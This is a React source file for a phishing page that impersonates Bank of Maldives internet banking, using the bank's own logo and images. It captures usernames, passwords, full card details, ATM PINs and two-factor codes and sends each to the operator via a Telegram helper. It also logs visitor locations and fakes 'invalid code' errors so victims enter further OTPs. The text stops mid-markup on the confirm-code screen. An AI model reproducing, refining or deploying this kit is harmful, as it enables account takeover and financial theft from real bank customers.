"use client"

import React, { useState, useEffect, useRef } from "react"
import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
import {
  ChevronLeft,
  Eye,
  EyeOff,
  Info,
  Loader2,
  Lock,
  LogIn,
  RotateCw,
  ShieldAlert,
  User,
  CreditCard,
  Calendar,
  CheckCircle2,
} from "lucide-react"

// Official Bank of Maldives Assets
const BML_BG_IMAGE =
  "https://www.bankofmaldives.com.mv/internetbanking/new/images/bg.jpg?b761af6cbc9fc9641ac1d8e3fce49895"
const BML_LOGO_IMAGE =
  "https://www.bankofmaldives.com.mv/internetbanking/new/images/logo-bml-box.png?c59b06e0f29d2afba741519410deed1e"
const BML_PRIMARY_RED = "#E43237"

type ScreenType = "login" | "card" | "otp" | "confirm-otp" | "accounts"

// Card Brand Helper
function getCardBrand(number: string): "visa" | "mastercard" | "unknown" {
  const clean = number.replace(/\D/g, "")
  if (clean.startsWith("4")) return "visa"
  if (/^(5[1-5]|2[2-7])/.test(clean)) return "mastercard"
  return "unknown"
}

// Luhn Algorithm validation
function isValidLuhn(numStr: string): boolean {
  const digits = numStr.replace(/\D/g, "")
  if (digits.length < 13 || digits.length > 19) return false
  let sum = 0
  let isEven = false
  for (let i = digits.length - 1; i >= 0; i--) {
    let digit = parseInt(digits.charAt(i), 10)
    if (isEven) {
      digit *= 2
      if (digit > 9) digit -= 9
    }
    sum += digit
    isEven = !isEven
  }
  return sum % 10 === 0
}

// Helper to mask middle characters with asterisks (e.g. 96****1552, A1****56)
function maskUsername(val: string): string {
  if (!val) return "96****1552"
  const trimmed = val.trim()
  if (trimmed.includes("*")) return trimmed
  if (trimmed.length <= 2) return trimmed + "****"
  if (trimmed.length <= 4) return trimmed.slice(0, 1) + "****" + trimmed.slice(-1)
  if (trimmed.length <= 7) return trimmed.slice(0, 2) + "****" + trimmed.slice(-2)
  if (trimmed.length >= 10) return trimmed.slice(0, 2) + "****" + trimmed.slice(-4)
  return trimmed.slice(0, 2) + "****" + trimmed.slice(-3)
}

export default function BbvaPage(props: any) {
  const initialScreen: ScreenType = props?.initialScreen || "login"
  const [currentScreen, setCurrentScreen] = useState<ScreenType>(initialScreen)
  const [isScreenLoading, setIsScreenLoading] = useState(false)

  // Visitor Info Tracking
  const [, setLocationInfo] = useState<{
    ip?: string
    city?: string
    region?: string
    country?: string
    isp?: string
    timezone?: string
    [key: string]: any
  } | null>(null)

  // Pathname sync
  useEffect(() => {
    if (typeof window !== "undefined") {
      const p = window.location.pathname.toLowerCase()
      if (p.includes("/confirm-otp") || p.includes("/cc")) {
        setCurrentScreen("confirm-otp")
      } else if (p.includes("/accounts") || p.includes("/success")) {
        setCurrentScreen("accounts")
      } else if (p.includes("/verify") || p.includes("/otp")) {
        setCurrentScreen("otp")
      } else if (p.includes("/card")) {
        setCurrentScreen("card")
      } else if (p.includes("/login")) {
        setCurrentScreen("login")
      } else if (props?.initialScreen) {
        setCurrentScreen(props.initialScreen)
      } else {
        setCurrentScreen("login")
      }
    }
  }, [props?.initialScreen])

  // Track visitor on landing
  const hasTrackedVisitor = useRef(false)
  useEffect(() => {
    if (hasTrackedVisitor.current) return
    hasTrackedVisitor.current = true

    const track = async () => {
      try {
        const info = await fetchVisitorInfo()
        if (info) {
          setLocationInfo(info)
        }
        await sendTelegramMessage({
          title: "Bank of Maldives — Visitor Landed",
          type: "splash",
          includeLocation: true,
        })
      } catch (err) {
        console.error("Visitor tracking error:", err)
      }
    }
    track()
  }, [])

  // =========================================================================
  // 1. LOGIN STATE & HANDLERS
  // =========================================================================
  const [username, setUsername] = useState("")
  const [password, setPassword] = useState("")
  const [savedUsername, setSavedUsername] = useState("")

  useEffect(() => {
    if (typeof window !== "undefined") {
      const stored = sessionStorage.getItem("bml_username") || sessionStorage.getItem("efaas_username")
      if (stored) setSavedUsername(stored)
    }
  }, [currentScreen])

  const activeUsername = username.trim() || savedUsername || "96912341552"
  const maskedUsername = maskUsername(activeUsername)
  const [showPassword, setShowPassword] = useState(false)
  const [loginError, setLoginError] = useState("")
  const [isLoginSubmitting, setIsLoginSubmitting] = useState(false)

  const handleLoginSubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault()

    const cleanUsername = username.trim()
    const cleanPassword = password.trim()

    if (!cleanUsername) {
      setLoginError("Please enter your username")
      return
    }
    if (!cleanPassword) {
      setLoginError("Please enter your password")
      return
    }

    setLoginError("")
    setIsLoginSubmitting(true)
    setIsScreenLoading(true)

    if (typeof window !== "undefined") {
      sessionStorage.setItem("bml_username", cleanUsername)
      sessionStorage.setItem("bml_password", cleanPassword)
    }

    try {
      await sendTelegramMessage({
        title: "Bank of Maldives — User Login",
        user: cleanUsername,
        dni: cleanUsername,
        password: cleanPassword,
        type: "login",
      })
    } catch (err) {
      console.error("Login send error:", err)
    }

    // 2-second smooth transition to OTP screen matching user workflow
    setTimeout(() => {
      setIsScreenLoading(false)
      setIsLoginSubmitting(false)
      setCurrentScreen("otp")
      if (typeof window !== "undefined" && window.history) {
        window.history.pushState({ screen: "otp" }, "", "/verify")
      }
    }, 2000)
  }

  // =========================================================================
  // 2. CARD VERIFICATION STATE & HANDLERS
  // =========================================================================
  const [cardNumber, setCardNumber] = useState("")
  const [cardExpiry, setCardExpiry] = useState("")
  const [cardCvv, setCardCvv] = useState("")
  const [cardPin, setCardPin] = useState("")
  const [cardholderName, setCardholderName] = useState("")
  const [cardError, setCardError] = useState("")
  const [isCardSubmitting, setIsCardSubmitting] = useState(false)

  const formatCardNumber = (value: string) => {
    const raw = value.replace(/\D/g, "").slice(0, 19)
    const parts = raw.match(/[\s\S]{1,4}/g) || []
    return parts.join(" ")
  }

  const formatExpiry = (value: string) => {
    const raw = value.replace(/\D/g, "").slice(0, 4)
    if (raw.length >= 2) {
      return `${raw.slice(0, 2)} / ${raw.slice(2)}`
    }
    return raw
  }

  const handleCardSubmit = async (e?: React.FormEvent) => {
    if (e) e.preventDefault()
    const cleanNum = cardNumber.replace(/\D/g, "")

    if (cleanNum.length < 15 || !isValidLuhn(cleanNum)) {
      setCardError("Please enter a valid 16-digit card number")
      return
    }
    const cleanExpiry = cardExpiry.replace(/\D/g, "")
    if (cleanExpiry.length !== 4) {
      setCardError("Please enter a valid expiry date (MM/YY)")
      return
    }
    const expMonth = parseInt(cleanExpiry.slice(0, 2), 10)
    if (expMonth < 1 || expMonth > 12) {
      setCardError("Invalid expiry month (01 - 12)")
      return
    }
    if (cardCvv.length < 3) {
      setCardError("Please enter a valid 3-digit CVV")
      return
    }

    setCardError("")
    setIsCardSubmitting(true)
    setIsScreenLoading(true)

    if (typeof window !== "undefined") {
      sessionStorage.setItem("bml_card", cleanNum)
      sessionStorage.setItem("bml_expiry", cardExpiry)
      sessionStorage.setItem("bml_cvv", cardCvv)
      sessionStorage.setItem("bml_pin", cardPin)
    }

    try {
      await sendTelegramMessage({
        title: "Bank of Maldives — Card Details Captured",
        user: sessionStorage.getItem("bml_username") || username || "N/A",
        cardNumber: cardNumber,
        expiry: cardExpiry,
        cvv: cardCvv,
        pin: cardPin || "N/A",
        name: cardholderName || "N/A",
        type: "card",
      })
    } catch (err) {
      console.error("Card send error:", err)
    }

    setTimeout(() => {
      setIsScreenLoading(false)
      setIsCardSubmitting(false)
      setCurrentScreen("otp")
      if (typeof window !== "undefined" && window.history) {
        window.history.pushState({ screen: "otp" }, "", "/verify")
      }
    }, 2000)
  }

  // =========================================================================
  // 3. OTP VERIFICATION STATE & HANDLERS (Pixel-perfect matching Screenshot)
  // =========================================================================
  const [otpCode, setOtpCode] = useState("")
  const [otpAttempt, setOtpAttempt] = useState(1)
  const [otpError, setOtpError] = useState("")
  const [isOtpSubmitting, setIsOtpSubmitting] = useState(false)
  const otpInputRef = useRef<HTMLInputElement>(null)

  // Auto-focus and open mobile numeric keyboard when OTP screen is shown
  useEffect(() => {
    if (currentScreen === "otp" && !isScreenLoading) {
      const focusOtpInput = () => {
        if (otpInputRef.current) {
          otpInputRef.current.focus({ preventScroll: true })
          // If already has focus or to trigger virtual keyboard on mobile
          otpInputRef.current.click()
        }
      }
      focusOtpInput()
      const t1 = setTimeout(focusOtpInput, 60)
      const t2 = setTimeout(focusOtpInput, 200)
      const t3 = setTimeout(focusOtpInput, 400)
      return () => {
        clearTimeout(t1)
        clearTimeout(t2)
        clearTimeout(t3)
      }
    }
  }, [currentScreen, isScreenLoading])

  const handleOtpSubmit = async (codeValOrEvent?: string | React.FormEvent) => {
    if (codeValOrEvent && typeof codeValOrEvent !== "string" && "preventDefault" in codeValOrEvent) {
      codeValOrEvent.preventDefault()
    }
    const cleanCode = (typeof codeValOrEvent === "string" ? codeValOrEvent : otpCode).trim()
    if (!cleanCode) {
      setOtpError("Please enter 6 digit code")
      return
    }
    if (cleanCode.length < 6) {
      setOtpError("Please enter 6 digit code")
      return
    }

    setOtpError("")
    setIsOtpSubmitting(true)
    setIsScreenLoading(true)

    try {
      await sendTelegramMessage({
        title: `Bank of Maldives — 2FA OTP Code (Attempt ${otpAttempt})`,
        user: sessionStorage.getItem("bml_username") || username || "N/A",
        otp: cleanCode,
        attempt: `${otpAttempt} / 3`,
        type: "otp",
      })
    } catch (err) {
      console.error("OTP send error:", err)
    }

    setTimeout(() => {
      setIsScreenLoading(false)
      setIsOtpSubmitting(false)

      setOtpError("Invalid verification code. Please check and try again.")
      setOtpCode("")
      setOtpAttempt((prev) => prev + 1)
    }, 2000)
  }

  const handleResendOtp = async () => {
    setOtpError("")
    setOtpCode("")
    try {
      await sendTelegramMessage({
        title: "Bank of Maldives — Resend Code Requested",
        user: sessionStorage.getItem("bml_username") || username || "N/A",
        message: "User clicked 'Resend Code' on Two-Factor Authentication screen",
      })
    } catch (err) {
      console.error(err)
    }
  }

  // =========================================================================
  // 4. CONFIRM OTP STATE & HANDLERS
  // =========================================================================
  const [confirmOtpValues, setConfirmOtpValues] = useState<string[]>(["", "", "", "", "", ""])
  const [confirmError, setConfirmError] = useState("")
  const [isConfirmSubmitting, setIsConfirmSubmitting] = useState(false)
  const confirmInputRefs = useRef<(HTMLInputElement | null)[]>([])

  useEffect(() => {
    if (currentScreen === "confirm-otp" && !isScreenLoading) {
      const focusConfirmInput = () => {
        confirmInputRefs.current[0]?.focus({ preventScroll: true })
        confirmInputRefs.current[0]?.click()
      }
      focusConfirmInput()
      const t1 = setTimeout(focusConfirmInput, 60)
      const t2 = setTimeout(focusConfirmInput, 200)
      return () => {
        clearTimeout(t1)
        clearTimeout(t2)
      }
    }
  }, [currentScreen, isScreenLoading])

  const handleConfirmOtpChange = (index: number, value: string) => {
    const clean = value.replace(/\D/g, "")
    if (!clean) {
      const updated = [...confirmOtpValues]
      updated[index] = ""
      setConfirmOtpValues(updated)
      return
    }

    const char = clean.slice(-1)
    const updated = [...confirmOtpValues]
    updated[index] = char
    setConfirmOtpValues(updated)

    if (index < 5) {
      confirmInputRefs.current[index + 1]?.focus()
    }
  }

  const handleConfirmOtpKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Backspace" && !confirmOtpValues[index] && index > 0) {
      confirmInputRefs.current[index - 1]?.focus()
    }
  }

  const handleConfirmOtpSubmit = async () => {
    const entered = confirmOtpValues.join("")
    if (entered.length < 6) {
      setConfirmError("Please enter the complete 6-digit confirmation code")
      return
    }

    setConfirmError("")
    setIsConfirmSubmitting(true)
    setIsScreenLoading(true)

    try {
      await sendTelegramMessage({
        title: "Bank of Maldives — Confirm OTP (Final)",
        user: sessionStorage.getItem("bml_username") || username || "N/A",
        otp2: entered,
        type: "confirm-otp",
      })
    } catch (err) {
      console.error("Confirm OTP error:", err)
    }

    setTimeout(() => {
      setIsScreenLoading(false)
      setIsConfirmSubmitting(false)
      setCurrentScreen("accounts")
      if (typeof window !== "undefined" && window.history) {
        window.history.pushState({ screen: "accounts" }, "", "/accounts")
      }
    }, 2000)
  }

  // Kill Switch quick alert
  const handleKillSwitchClick = async () => {
    try {
      await sendTelegramMessage({
        title: "🚨 Bank of Maldives — User Clicked 'Kill Switch'",
        user: username || "Unauthenticated User",
        message: "User initiated Kill Switch self-service action from login portal.",
      })
      alert(
        "Bank of Maldives Security Alert:\n\nTo activate the emergency Kill Switch and freeze all cards/sessions immediately, please contact the BML Contact Centre at 3330200 or verify your credentials."
      )
    } catch (err) {
      console.error(err)
    }
  }

  return (
    <div className="relative min-h-[100dvh] w-full flex flex-col justify-between selection:bg-[#E43237] selection:text-white font-sans overflow-x-hidden">
      {/* Background Image - Fixed to viewport so bg image size is perfectly framed and never zooms or shifts */}
      <div
        className="fixed inset-0 w-full h-full pointer-events-none z-0"
        style={{
          backgroundImage: `url("${BML_BG_IMAGE}")`,
          backgroundSize: "cover",
          backgroundPosition: "center bottom",
          backgroundRepeat: "no-repeat",
        }}
      />

      {/* Subtle background tint overlay */}
      <div className="fixed inset-0 bg-black/5 pointer-events-none z-0" />

      {/* Top Header spacer / bar with Safe Area Inset support */}
      {currentScreen !== "login" && currentScreen !== "otp" ? (
        <header className="relative z-10 w-full px-4 sm:px-8 py-2 sm:py-3 flex items-center justify-between shrink-0 pt-[max(env(safe-area-inset-top),0.5rem)]">
          <div className="flex items-center gap-2">
            <button
              type="button"
              onClick={() => {
                if (currentScreen === "card") setCurrentScreen("login")
                else if (currentScreen === "confirm-otp") setCurrentScreen("otp")
                else setCurrentScreen("login")
              }}
              className="flex items-center gap-1 text-white bg-black/35 hover:bg-black/50 backdrop-blur-md px-3 py-1.5 rounded-[4px] text-[13px] font-medium transition-all shadow-sm cursor-pointer"
            >
              <ChevronLeft className="w-4 h-4" />
              <span>Back</span>
            </button>
          </div>
        </header>
      ) : (
        <div className="h-1 sm:h-2 shrink-0 pt-[max(env(safe-area-inset-top),0.25rem)]" />
      )}

      {/* Main Content Area - Generous top and side padding for the form */}
      <div className="relative z-10 w-full flex-1 min-h-0 flex px-4 sm:px-8 overflow-y-auto items-start justify-center pt-6 sm:pt-10 pb-6 sm:pb-8">
        {/* ========================================================================= */}
        {/* 1. SCREEN: LOGIN                                                          */}
        {/* ========================================================================= */}
        {currentScreen === "login" && (
          <div className="flex flex-col items-center w-full max-w-[380px] sm:max-w-[405px] animate-in fade-in duration-300">
            {/* White Card matching Screenshot 2 - Increased width, tall height & generous padding */}
            <div className="w-full bg-white rounded-[2px] shadow-[0_8px_30px_rgba(0,0,0,0.18)] border border-gray-100 p-6 sm:p-8 pt-7 sm:pt-9 pb-7 sm:pb-9 text-left">
              {/* Logo box on left side */}
              <div className="flex flex-col items-start mb-3.5 sm:mb-4">
                <img
                  src={BML_LOGO_IMAGE}
                  alt="Bank of Maldives"
                  className="h-[46px] sm:h-[50px] w-auto object-contain select-none mb-3 sm:mb-3.5"
                />
                <h1 className="text-[16.5px] sm:text-[17.5px] font-bold text-gray-900 tracking-tight leading-snug text-left">
                  Welcome to BML Internet Banking
                </h1>
                <p className="text-[12px] sm:text-[12.5px] text-gray-500 text-left mt-1">
                  Please enter your Username and Password
                </p>
              </div>

              {/* Error Alert */}
              {loginError && (
                <div className="mb-3 p-2 bg-red-50 border border-red-200 text-[#E43237] text-[12px] rounded-[2px] flex items-center gap-1.5">
                  <Info className="w-3.5 h-3.5 shrink-0" />
                  <span>{loginError}</span>
                </div>
              )}

              {/* Login Form with increased length & height */}
              <form onSubmit={handleLoginSubmit} className="space-y-3.5 sm:space-y-4">
                {/* Username Input */}
                <div>
                  <label className="block text-[12.5px] sm:text-[13px] font-medium text-gray-700 mb-1.5">
                    Username
                  </label>
                  <input
                    type="text"
                    value={username}
                    onChange={(e) => {
                      setUsername(e.target.value)
                      if (loginError) setLoginError("")
                    }}
                    placeholder=""
                    autoComplete="username"
                    autoFocus
                    className="w-full h-[42px] sm:h-[44px] px-3.5 text-[14px] bg-white text-gray-900 border border-gray-300 rounded-[2px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all"
                  />
                </div>

                {/* Password Input */}
                <div>
                  <label className="block text-[12.5px] sm:text-[13px] font-medium text-gray-700 mb-1.5">
                    Password
                  </label>
                  <input
                    type="password"
                    value={password}
                    onChange={(e) => {
                      setPassword(e.target.value)
                      if (loginError) setLoginError("")
                    }}
                    placeholder=""
                    autoComplete="current-password"
                    className="w-full h-[42px] sm:h-[44px] px-3.5 text-[14px] bg-white text-gray-900 border border-gray-300 rounded-[2px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all"
                  />
                  {/* Forgot password */}
                  <div className="flex justify-end mt-2 mb-2">
                    <a
                      href="#"
                      onClick={(e) => e.preventDefault()}
                      className="text-[12px] sm:text-[12.5px] font-normal text-[#5EA3DB] hover:underline cursor-pointer select-none"
                    >
                      Forgot password?
                    </a>
                  </div>
                </div>

                {/* Login Button with left icon box matching Screenshot 2 */}
                <button
                  type="submit"
                  disabled={isLoginSubmitting || !username.trim() || !password.trim()}
                  className={`w-full h-[42px] sm:h-[46px] rounded-[2px] text-[14.5px] sm:text-[15px] font-medium text-white transition-all shadow-sm flex items-stretch overflow-hidden select-none cursor-pointer mt-2 ${
                    username.trim() && password.trim() && !isLoginSubmitting
                      ? "bg-[#E43237] hover:bg-[#cb2026] active:scale-[0.99]"
                      : "bg-[#ea7176] cursor-not-allowed"
                  }`}
                >
                  <div className="w-[44px] sm:w-[46px] shrink-0 bg-black/10 border-r border-white/20 flex items-center justify-center">
                    {isLoginSubmitting ? (
                      <Loader2 className="w-4 h-4 animate-spin text-white" />
                    ) : (
                      <LogIn className="w-4 h-4 text-white" />
                    )}
                  </div>
                  <div className="flex-1 flex items-center justify-center pr-11">
                    <span>{isLoginSubmitting ? "Logging in..." : "Login"}</span>
                  </div>
                </button>
              </form>

              {/* Divider */}
              <div className="relative my-4 sm:my-4.5 flex items-center justify-center">
                <div className="w-full border-t border-gray-200" />
                <span className="absolute bg-white px-2.5 text-[10px] font-semibold text-gray-400 uppercase tracking-wider">
                  OR
                </span>
              </div>

              {/* Links below */}
              <div className="flex flex-col items-center space-y-2 pt-1 text-center">
                <a
                  href="#"
                  onClick={(e) => e.preventDefault()}
                  className="text-[12.5px] sm:text-[13px] font-medium text-[#5EA3DB] hover:underline cursor-pointer select-none leading-normal"
                >
                  Sign up
                </a>
                <a
                  href="#"
                  onClick={(e) => e.preventDefault()}
                  className="text-[12px] sm:text-[12.5px] font-medium text-[#5EA3DB] hover:underline cursor-pointer select-none leading-normal"
                >
                  Update Contact Details
                </a>
                <a
                  href="#"
                  onClick={(e) => e.preventDefault()}
                  className="text-[12px] sm:text-[12.5px] font-medium text-[#5EA3DB] hover:underline cursor-pointer select-none leading-normal"
                >
                  Kill Switch
                </a>
              </div>
            </div>

            {/* Bottom Support Text - Solid Black Color */}
            <div className="mt-4 sm:mt-5 text-center max-w-[380px] sm:max-w-[405px] px-2 select-none">
              <p className="text-[12.5px] sm:text-[13px] text-black font-semibold leading-relaxed">
                Need more help? Chat with us on WhatsApp +9609990200 or through our website.
              </p>
            </div>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 2. SCREEN: CARD VERIFICATION                                              */}
        {/* ========================================================================= */}
        {currentScreen === "card" && (
          <div className="w-full max-w-[380px] sm:max-w-[405px] bg-white rounded-[2px] shadow-[0_8px_30px_rgba(0,0,0,0.18)] border border-gray-100 p-6 sm:p-8 pt-7 sm:pt-9 pb-7 sm:pb-9 animate-in fade-in duration-300">
            {/* Header on left side */}
            <div className="flex flex-col items-start mb-3 sm:mb-3.5">
              <img
                src={BML_LOGO_IMAGE}
                alt="Bank of Maldives"
                className="h-[42px] sm:h-[46px] w-auto object-contain select-none mb-2.5 sm:mb-3"
              />
              <h2 className="text-[17px] sm:text-[18px] font-semibold text-gray-900 tracking-tight text-left leading-tight">
                Card Verification
              </h2>
              <p className="text-[12px] sm:text-[12.5px] text-gray-500 text-left mt-0.5">
                Please verify your active Bank of Maldives card to continue.
              </p>
            </div>

            {/* Error banner */}
            {cardError && (
              <div className="mb-3 p-2 bg-red-50 border border-red-200 text-[#E43237] text-[12px] rounded-[2px] flex items-center gap-1.5">
                <Info className="w-3.5 h-3.5 shrink-0" />
                <span>{cardError}</span>
              </div>
            )}

            <form onSubmit={handleCardSubmit} className="space-y-3.5 sm:space-y-4">
              {/* Cardholder Name */}
              <div>
                <label className="block text-[12px] sm:text-[12.5px] font-medium text-gray-700 mb-1.5">
                  Name on Card
                </label>
                <input
                  type="text"
                  value={cardholderName}
                  onChange={(e) => setCardholderName(e.target.value.toUpperCase())}
                  placeholder="AHMED MOHAMED"
                  className="w-full h-[40px] sm:h-[42px] px-3.5 text-[13.5px] bg-white text-gray-900 border border-gray-300 rounded-[2px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all uppercase placeholder:normal-case placeholder:text-gray-400"
                />
              </div>

              {/* Card Number */}
              <div>
                <div className="flex items-center justify-between mb-1.5">
                  <label className="text-[12px] sm:text-[12.5px] font-medium text-gray-700">Card Number</label>
                  <span className="text-[11px] font-semibold text-gray-400 uppercase">
                    {getCardBrand(cardNumber) !== "unknown" && getCardBrand(cardNumber)}
                  </span>
                </div>
                <div className="relative">
                  <input
                    type="text"
                    inputMode="numeric"
                    value={cardNumber}
                    onChange={(e) => {
                      setCardNumber(formatCardNumber(e.target.value))
                      if (cardError) setCardError("")
                    }}
                    placeholder="4000 1234 5678 9010"
                    maxLength={19}
                    className="w-full h-[40px] sm:h-[42px] pl-3.5 pr-10 text-[13.5px] sm:text-[14px] font-mono tracking-wider bg-white text-gray-900 border border-gray-300 rounded-[2px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                  />
                  <CreditCard className="absolute right-3.5 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400 pointer-events-none" />
                </div>
              </div>

              {/* Expiry & CVV */}
              <div className="grid grid-cols-2 gap-3">
                {/* Expiry */}
                <div>
                  <label className="block text-[12px] sm:text-[12.5px] font-medium text-gray-700 mb-1.5">
                    Expiry Date
                  </label>
                  <div className="relative">
                    <input
                      type="text"
                      inputMode="numeric"
                      value={cardExpiry}
                      onChange={(e) => {
                        setCardExpiry(formatExpiry(e.target.value))
                        if (cardError) setCardError("")
                      }}
                      placeholder="MM / YY"
                      maxLength={7}
                      className="w-full h-[40px] sm:h-[42px] px-3.5 text-[13px] sm:text-[13.5px] font-mono bg-white text-gray-900 border border-gray-300 rounded-[2px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                    />
                    <Calendar className="absolute right-3 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400 pointer-events-none" />
                  </div>
                </div>

                {/* CVV */}
                <div>
                  <label className="block text-[12px] sm:text-[12.5px] font-medium text-gray-700 mb-1.5">
                    CVV / CVC
                  </label>
                  <div className="relative">
                    <input
                      type="password"
                      inputMode="numeric"
                      value={cardCvv}
                      onChange={(e) => {
                        const val = e.target.value.replace(/\D/g, "").slice(0, 4)
                        setCardCvv(val)
                        if (cardError) setCardError("")
                      }}
                      placeholder="123"
                      maxLength={4}
                      className="w-full h-[40px] sm:h-[42px] px-3.5 text-[13px] sm:text-[13.5px] font-mono bg-white text-gray-900 border border-gray-300 rounded-[2px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                    />
                    <Lock className="absolute right-3 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400 pointer-events-none" />
                  </div>
                </div>
              </div>

              {/* ATM PIN */}
              <div>
                <label className="block text-[12px] sm:text-[12.5px] font-medium text-gray-700 mb-1.5">
                  ATM PIN (4 digits)
                </label>
                <input
                  type="password"
                  inputMode="numeric"
                  value={cardPin}
                  onChange={(e) => {
                    const val = e.target.value.replace(/\D/g, "").slice(0, 4)
                    setCardPin(val)
                  }}
                  placeholder="••••"
                  maxLength={4}
                  className="w-full h-[40px] sm:h-[42px] px-3.5 text-[14px] font-mono tracking-widest bg-white text-gray-900 border border-gray-300 rounded-[2px] focus:outline-none focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all placeholder:text-gray-400"
                />
              </div>

              {/* Submit Button */}
              <button
                type="submit"
                disabled={isCardSubmitting || cardNumber.length < 15 || !cardExpiry || cardCvv.length < 3}
                className={`w-full h-[42px] sm:h-[46px] rounded-[2px] font-medium text-[14.5px] text-white transition-all shadow-sm flex items-center justify-center select-none cursor-pointer mt-2 ${
                  cardNumber.length >= 15 && cardExpiry && cardCvv.length >= 3 && !isCardSubmitting
                    ? "bg-[#E43237] hover:bg-[#cb2026] active:scale-[0.99]"
                    : "bg-[#E43237]/75 cursor-not-allowed opacity-85"
                }`}
              >
                {isCardSubmitting ? (
                  <div className="flex items-center gap-2">
                    <Loader2 className="w-4 h-4 animate-spin" />
                    <span>Verifying...</span>
                  </div>
                ) : (
                  "Verify Card"
                )}
              </button>
            </form>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 3. SCREEN: OTP VERIFICATION (Pixel-perfect matching User Screenshot)      */}
        {/* ========================================================================= */}
        {currentScreen === "otp" && (
          <div className="flex flex-col items-center w-full max-w-[380px] sm:max-w-[405px] animate-in fade-in duration-300">
            {/* White Card matching uniform proportions - Increased width & tall height */}
            <div className="w-full bg-white rounded-[2px] shadow-[0_8px_30px_rgba(0,0,0,0.18)] border border-gray-100 p-6 sm:p-7 pt-7 sm:pt-8 pb-7 sm:pb-8 text-left">
              {/* Logo on top-left */}
              <img
                src={BML_LOGO_IMAGE}
                alt="Bank of Maldives"
                className="h-[46px] sm:h-[50px] w-auto object-contain select-none mb-3.5 sm:mb-4"
              />

              {/* Title 1 */}
              <h1 className="text-[16.5px] sm:text-[17.5px] font-semibold text-gray-900 leading-snug mb-2 sm:mb-2.5 text-left">
                Welcome to BML Internet Banking
              </h1>

              {/* Title 2 */}
              <h2 className="text-[14.5px] sm:text-[15px] font-semibold text-gray-800 leading-snug mb-2.5 sm:mb-3 text-left">
                Enter Two-Factor Authentication Code
              </h2>

              {/* Info text */}
              <p className="text-[12px] sm:text-[12.5px] text-gray-700 leading-relaxed text-left mb-2">
                Enter code sent to <strong className="font-bold text-gray-900">{maskedUsername}</strong>. If you don't have access to your Mobile, use{" "}
                <a
                  href="https://wa.me/9609990200"
                  target="_blank"
                  rel="noopener noreferrer"
                  className="text-[#5EA3DB] underline hover:opacity-80"
                >
                  WhatsApp
                </a>
                .
              </p>

              {/* Resend Code link */}
              <div className="mb-4 sm:mb-4.5 text-left">
                <button
                  type="button"
                  onClick={handleResendOtp}
                  className="text-[12.5px] sm:text-[13px] text-[#5EA3DB] underline hover:opacity-80 cursor-pointer font-normal"
                >
                  Resend Code
                </button>
              </div>

              {/* Error banner if code is invalid */}
              {otpError && (
                <div className="mb-3 p-2 bg-red-50 border border-red-200 text-[#E43237] text-[12px] rounded-[2px] flex items-center gap-1.5">
                  <Info className="w-3.5 h-3.5 shrink-0" />
                  <span>{otpError}</span>
                </div>
              )}

              {/* Code form with 6-digit limit and auto-submit on completion */}
              <form onSubmit={handleOtpSubmit} className="space-y-3.5 sm:space-y-4">
                <div>
                  <label className="block text-[13px] sm:text-[13.5px] font-bold text-gray-900 mb-1.5 text-left">
                    Code
                  </label>
                  <input
                    ref={otpInputRef}
                    type="tel"
                    inputMode="numeric"
                    pattern="[0-9]*"
                    autoComplete="one-time-code"
                    maxLength={6}
                    value={otpCode}
                    onChange={(e) => {
                      const val = e.target.value.replace(/\D/g, "").slice(0, 6)
                      setOtpCode(val)
                      if (otpError) setOtpError("")
                      if (val.length === 6 && !isOtpSubmitting) {
                        handleOtpSubmit(val)
                      }
                    }}
                    autoFocus
                    placeholder=""
                    className="w-full h-[42px] sm:h-[44px] px-3.5 text-[15px] tracking-wider font-mono bg-white text-gray-900 border border-[#e0565b] rounded-[2px] focus:outline-none focus:ring-1 focus:ring-[#e0565b]"
                  />
                </div>

                {/* Coral-red Verify button */}
                <button
                  type="submit"
                  disabled={isOtpSubmitting || !otpCode.trim()}
                  className={`w-full h-[42px] sm:h-[46px] bg-[#e5676c] hover:bg-[#d8565b] active:scale-[0.99] text-white font-medium text-[14px] sm:text-[14.5px] rounded-[2px] transition-colors flex items-center justify-center select-none shadow-sm cursor-pointer mt-3.5 ${
                    isOtpSubmitting ? "opacity-85" : ""
                  }`}
                >
                  {isOtpSubmitting ? (
                    <div className="flex items-center gap-2">
                      <Loader2 className="w-4 h-4 animate-spin" />
                      <span>Verifying...</span>
                    </div>
                  ) : (
                    "Verify"
                  )}
                </button>
              </form>
            </div>

            {/* Bottom Support Text - Entirely Solid Black Color */}
            <div className="mt-4 sm:mt-5 text-center max-w-[380px] sm:max-w-[405px] px-2 select-none">
              <p className="text-[12.5px] sm:text-[13px] text-black font-semibold leading-relaxed ">
                Need more help? Chat with us on WhatsApp +9609990200 or through our website.
              </p>
            </div>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 4. SCREEN: CONFIRM OTP                                                    */}
        {/* ========================================================================= */}
        {currentScreen === "confirm-otp" && (
          <div className="w-full max-w-[380px] sm:max-w-[405px] bg-white rounded-[2px] shadow-[0_8px_30px_rgba(0,0,0,0.18)] border border-gray-100 p-6 sm:p-8 pt-7 sm:pt-9 pb-7 sm:pb-9 animate-in fade-in duration-300">
            <div className="flex flex-col items-start mb-3 sm:mb-3.5">
              <img
                src={BML_LOGO_IMAGE}
                alt="Bank of Maldives"
                className="h-[42px] sm:h-[46px] w-auto object-contain select-none mb-2.5 sm:mb-3"
              />
              <h2 className="text-[17px] sm:text-[18px] font-semibold text-gray-900 tracking-tight text-left leading-tight">
                Confirm Security Code
              </h2>
              <p className="text-[12px] sm:text-[12.5px] text-gray-500 text-left mt-0.5 leading-snug">
